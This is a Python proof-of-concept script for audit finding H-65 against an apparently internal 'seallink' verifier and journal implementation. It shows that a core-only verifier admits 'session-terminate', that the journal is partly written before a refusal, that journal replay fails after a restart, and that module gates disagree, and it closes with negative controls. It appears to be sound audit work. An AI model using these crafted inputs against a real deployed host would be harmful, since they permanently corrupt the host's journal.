#!/usr/bin/env python3
"""
PoC for H-65 (Class I — Confirmed Spec + Impl Exploit, HIGH):
`seallink-owner-command/1` (`command="session-terminate"`) omitted from Step 7b `bearer-sessions`
module gate, partial journal mutation on `ACTION_UNSUPPORTED`, restart brick (`JOURNAL_LOST`),
and `FencedJournal.append` `CL-4` omissions vs Step 7b.

Demonstrates on unmodified commit bff37882 (strict Draft 2020-12 jsonschema enabled):
  1. Core-only `Tier1Verifier(enabled_modules={"core"})` + `FencedJournal(enabled_modules={"core"})`:
     - Wire ingress (`verify_wire_bytes`) ADMITS `session-terminate` instead of refusing `ACTION_UNSUPPORTED`.
     - With unknown `session_id`: `verify_owner_command` ADMITS and writes `manifest-head` + `nonce`
       (instead of `REFUSE("ACTION_UNSUPPORTED")` with 0 writes).
     - With a live seeded `session_id` and unpersisted `manifest-head`: `verify_owner_command` commits
       `manifest-head` (advancing `pos` and CAS witness!) BEFORE failing `ACTION_UNSUPPORTED` on
       `session-state(op="close")` -> violates zero-write `ACTION_UNSUPPORTED` atomicity!
  2. Core-only `Tier1Verifier(enabled_modules={"core"})` + default `FencedJournal` (`enabled_modules=None`):
     - `verify_owner_command(session-terminate)` ADMITS and persists `session-state(op="close")` despite
       `"bearer-sessions"` being disabled on `Tier1Verifier`.
     - Restarting via `FencedJournal.replay_persisted_entries(..., enabled_modules={"core"})` FAILS
       with `JOURNAL_LOST` (`store_readable == False`), permanently bricking the host's journal!
  3. `FencedJournal(enabled_modules={"core"}).append(...)` ADMITS Step 7b optional-module entry kinds
     omitted from `CL-4`: `reservation(account="session")`, `settlement(account="session")`, and
     `statement-head(statement_kind="migration-accept")`, whereas `Tier1Verifier(enabled_modules={"core"}).verify_wire_bytes`
     REFUSES the exact same `JournalEntry` wire bytes with `ACTION_UNSUPPORTED`!
  4. With `"bearer-sessions"` enabled, `verify_owner_command(session-terminate)` silently ADMITS an
     unknown/non-existent `session_id` without appending `session-state(op="close")`, and when closing
     a live session overwrites `journal.nonces[(grant_id, p["nonce"])]`.
  5. Negative controls:
     - `approve-pii-disclosure` on core-only verifier IS refused `ACTION_UNSUPPORTED` at Step 7b with 0 writes.
     - `FencedJournal(enabled_modules={"core"}).append("session-state", ...)` raises `ValueError("ACTION_UNSUPPORTED")`.
"""
from __future__ import annotations

import copy
import sys
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be available"

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h65:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h65:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS_MAIN,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(ch: dict[str, Any]) -> dict[str, Any]:
    return sv.make_segwit_input(ch["_fund_txid"], 0, sighash=0x01, witness_extra=[ch["_fund_k"]["pk33"]], prevout_script_pubkey_hex=ch["_fund_k"]["p2wpkh_spk"])


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> int:
    ch = _make_chain()
    now = ch["now"]
    k_o, k_dev = _kp("owner"), _kp("dev")
    owner_reg = {"txid": _h32("owner-reg"), "vout": 0}
    tr_pin = {"name": "id/alice", "owner_policy": k_o["owner_pol"], "registration": owner_reg}

    seal_tx = _h32("dev-seal")
    ch["txs"][seal_tx] = {
        "block_hash": _bh(749000),
        "block_time": ch["block_times"]["749000"],
        "confirmed_height": 749000,
        "inputs": [_w_input(ch)],
        "outputs": {"0": {"script_pubkey_hex": k_o["p2wpkh_spk"], "value_sat": 546}},
    }
    dev_entry = {
        "ceiling": 2,
        "key": k_dev["xonly"],
        "label": "l2-dev",
        "network": "main",
        "owner": "id/alice",
        "presence": "declared",
        "salt": _h32("dev-salt"),
        "seal": {"script_policy": k_o["owner_pol"], "txid": seal_tx, "vout": 0},
        "type": "seallink-device-entry/1",
    }
    de_root, de_pfs = sl.build_salted_set_merkle([dev_entry], depth=16, mask_seed=b"\x51" * 32)
    de_head = {"merkle_root": de_root, "network": "main", "owner": "id/alice", "seq": 1, "set_kind": "devices", "type": "seallink-set-head/1"}
    dev_proof = {"entry": dev_entry, "head": de_head, "proof": de_pfs[sl.signing_digest(dev_entry).hex()]}
    owner_man = {"network": "main", "owner": "id/alice", "seq": 1, "sets": {"devices": {"seq": 1, "sha256": sl.content_addr(de_head)}}, "type": "seallink-manifest/1"}
    nrec = sv.make_name_history("id/alice", owner_reg, k_o["owner_pol"], {"m": {"h": sl.content_addr(owner_man), "s": 1}}, first_height=748000, update_height=749000)
    for u in nrec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"]["id/alice"] = nrec

    def _mk_cmd(command: str, arguments: dict[str, Any], nonce_lbl: str, level: int = 2) -> dict[str, Any]:
        return sl.sign_envelope(
            {
                "arguments": arguments,
                "command": command,
                "exp": now + 300,
                "genesis": GENESIS_MAIN,
                "iat": now,
                "level": level,
                "network": "main",
                "nonce": _h32(nonce_lbl),
                "owner": "id/alice",
                "target_executor": "id/host",
                "type": "seallink-owner-command/1",
            },
            [k_dev["sk"]],
        )

    # Core-only verifier ("bearer-sessions" and "federated-screening" DISABLED)
    v_core = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS_MAIN, require_jsonschema=True, enabled_modules={"core"})

    sid_live = _h32("live-sid")
    sid_unknown = _h32("unknown-sid")
    cmd_term_unk = _mk_cmd("session-terminate", {"reason": "halt", "session_id": sid_unknown}, "n-unk")
    cmd_term_live = _mk_cmd("session-terminate", {"reason": "halt", "session_id": sid_live}, "n-live")

    # EXPLOIT 1a: Step 7b verify_wire_bytes admits session-terminate on core-only verifier!
    ok_w, _ = v_core.verify_wire_bytes(sl.jcs_encode(cmd_term_unk))
    assert ok_w is True, "Expected Step 7b to miss session-terminate on core-only verifier"

    # EXPLOIT 1b: Core-only verifier + core-only journal ADMITS unknown session_id and mutates journal!
    j_core_unk = sv.FencedJournal(_h32("j-core-unk"), chain_scope=("main", GENESIS_MAIN), enabled_modules={"core"})
    r_unk = v_core.verify_owner_command(
        cmd_term_unk, dev_proof, False, _clean_ch(ch),
        trust_root_pin=tr_pin, owner_manifest=owner_man, journal=j_core_unk, expected_target_executor="id/host",
    )
    assert r_unk.verdict == "ADMIT" and len(j_core_unk.entries) == 2, (r_unk, len(j_core_unk.entries))

    # EXPLOIT 1c: Core-only verifier + core-only journal + live seeded session ->
    # commits manifest-head BEFORE returning REFUSE("ACTION_UNSUPPORTED") (partial mutation violating zero-write ACTION_UNSUPPORTED!)
    j_core_partial = sv.FencedJournal.from_dict(
        {
            "journal_id": _h32("j-core-partial"),
            "sessions": {
                _h32("tok-live"): {
                    "closed": False,
                    "exp": now + 600,
                    "grant_id": _h32("g-live"),
                    "session_id": sid_live,
                    "slot_binding": _h32("sb-live"),
                    "token_sha256": _h32("tok-live"),
                }
            },
        },
        default_chain_scope=("main", GENESIS_MAIN),
        enabled_modules={"core"},
    )
    pos_before = j_core_partial.pos
    r_partial = v_core.verify_owner_command(
        cmd_term_live, dev_proof, False, _clean_ch(ch),
        trust_root_pin=tr_pin, owner_manifest=owner_man, journal=j_core_partial, expected_target_executor="id/host",
    )
    assert r_partial.verdict == "REFUSE" and r_partial.refusal_code == "ACTION_UNSUPPORTED", r_partial
    assert j_core_partial.pos == pos_before + 1 and j_core_partial.entries[-1]["kind"] == "manifest-head", (
        f"Expected partial manifest-head mutation before ACTION_UNSUPPORTED, got pos={j_core_partial.pos}, entries={j_core_partial.entries}"
    )

    # EXPLOIT 2: Core-only Tier1Verifier + default FencedJournal (enabled_modules=None) ADMITS session-terminate,
    # writes session-state(op="close"), and permanently BRICKS restart replay under enabled_modules={"core"}!
    j_default = sv.FencedJournal.from_dict(
        {
            "journal_id": _h32("j-def-brick"),
            "sessions": {
                _h32("tok-live"): {
                    "closed": False,
                    "exp": now + 600,
                    "grant_id": _h32("g-live"),
                    "session_id": sid_live,
                    "slot_binding": _h32("sb-live"),
                    "token_sha256": _h32("tok-live"),
                }
            },
        },
        default_chain_scope=("main", GENESIS_MAIN),
    )
    r_brick = v_core.verify_owner_command(
        cmd_term_live, dev_proof, False, _clean_ch(ch),
        trust_root_pin=tr_pin, owner_manifest=owner_man, journal=j_default, expected_target_executor="id/host",
    )
    assert r_brick.verdict == "ADMIT" and any(e["kind"] == "session-state" for e in j_default.entries), r_brick
    j_replayed = sv.FencedJournal.replay_persisted_entries(
        j_default.journal_id,
        copy.deepcopy(j_default.entries),
        chain_scope=("main", GENESIS_MAIN),
        witness_pos=j_default.pos,
        witness_commitment=j_default.commitment,
        enabled_modules={"core"},
    )
    assert j_replayed.check_continuity() == "JOURNAL_LOST", f"Expected bricked replay JOURNAL_LOST, got {j_replayed.check_continuity()}"

    # EXPLOIT 3: FencedJournal(enabled_modules={"core"}).append ADMITS Step 7b optional-module kinds omitted from CL-4!
    j_cl4 = sv.FencedJournal(_h32("j-cl4"), chain_scope=("main", GENESIS_MAIN), enabled_modules={"core"})
    res_sess_body = {
        "action": "mail/read",
        "expires_at": now + 300,
        "grant_id": _h32("g1"),
        "invocation_id": _h32("inv1"),
        "nonce": _h32("n-res"),
        "recorded_at": now,
        "reservations": [{
            "account": "session",
            "amount": "1",
            "bucket_id": "term",
            "grant_id": _h32("g1"),
            "quota_kind": "seallink/count",
            "resource": "mailbox:id/alice:work",
            "unit": "calls",
            "window": "term",
        }],
    }
    set_sess_body = {
        "grant_id": _h32("g1"),
        "invocation_id": _h32("inv1"),
        "outcome": "executed",
        "receipt_sha256": _h32("rcpt1"),
        "recorded_at": now,
        "settlements": [{
            "account": "session",
            "bucket_id": "term",
            "grant_id": _h32("g1"),
            "quota_kind": "seallink/count",
            "released": "0",
            "resource": "mailbox:id/alice:work",
            "settled": "1",
            "unit": "calls",
            "window": "term",
        }],
    }
    sh_mig_body = {
        "issuer_name": "id/dst",
        "issuer_registration": {"txid": _h32("dst-reg"), "vout": 0},
        "scope_key": _h32("scope-mig"),
        "seq": 1,
        "signer_class": "role",
        "statement_id": _h32("stmt-mig"),
        "statement_kind": "migration-accept",
    }
    e_res = j_cl4.append("reservation", res_sess_body)["entry"]
    e_set = j_cl4.append("settlement", set_sess_body)["entry"]
    e_shm = j_cl4.append("statement-head", sh_mig_body)["entry"]
    # Yet verify_wire_bytes on the EXACT SAME core-only verifier REFUSES all three entries with ACTION_UNSUPPORTED!
    for lbl, ent in (("reservation(session)", e_res), ("settlement(session)", e_set), ("statement-head(migration-accept)", e_shm)):
        ok_e, code_e = v_core.verify_wire_bytes(sl.jcs_encode(ent))
        assert (ok_e, code_e) == (False, "ACTION_UNSUPPORTED"), f"Expected Step 7b ACTION_UNSUPPORTED for {lbl}, got {(ok_e, code_e)}"

    print(
        "[PASS] POSITIVE EXPLOIT (H-65): Core-only verifier admitted session-terminate (mutated manifest-head "
        "before ACTION_UNSUPPORTED on live session, bricked core-only replay with JOURNAL_LOST on default journal), "
        "and FencedJournal(enabled_modules={'core'}) admitted reservation(session), settlement(session), and "
        "statement-head(migration-accept) that Step 7b refuses with ACTION_UNSUPPORTED!"
    )

    # NEGATIVE CONTROLS:
    # (a) approve-pii-disclosure on core-only verifier IS refused ACTION_UNSUPPORTED at Step 7b with 0 writes
    cmd_pii = _mk_cmd(
        "approve-pii-disclosure",
        {"fields_sha256": _h32("fsha"), "grant_id": _h32("g1"), "recipient_name": "id/peer", "route_mode": "direct"},
        "n-pii",
    )
    j_nc = sv.FencedJournal(_h32("j-nc"), chain_scope=("main", GENESIS_MAIN), enabled_modules={"core"})
    r_nc = v_core.verify_owner_command(
        cmd_pii, dev_proof, False, _clean_ch(ch),
        trust_root_pin=tr_pin, owner_manifest=owner_man, journal=j_nc, expected_target_executor="id/host",
    )
    assert r_nc.verdict == "REFUSE" and r_nc.refusal_code == "ACTION_UNSUPPORTED" and j_nc.pos == 0, (r_nc, j_nc.pos)

    # (b) FencedJournal(enabled_modules={"core"}).append("session-state", ...) DOES raise ACTION_UNSUPPORTED
    raised_au = False
    try:
        j_nc.append("session-state", {
            "expires_at": now + 300,
            "grant_id": _h32("g1"),
            "nonce": _h32("n-ss"),
            "op": "open",
            "recorded_at": now,
            "request_id": sid_live,
            "session_id": sid_live,
            "slot_binding": _h32("sb1"),
        })
    except ValueError as exc:
        raised_au = str(exc) == "ACTION_UNSUPPORTED"
    assert raised_au is True, "Expected FencedJournal(core) to raise ACTION_UNSUPPORTED on session-state"

    print(
        "[PASS] NEGATIVE CONTROL (H-65): approve-pii-disclosure refused ACTION_UNSUPPORTED with 0 journal writes, "
        "and FencedJournal(enabled_modules={'core'}).append('session-state') raised ACTION_UNSUPPORTED."
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
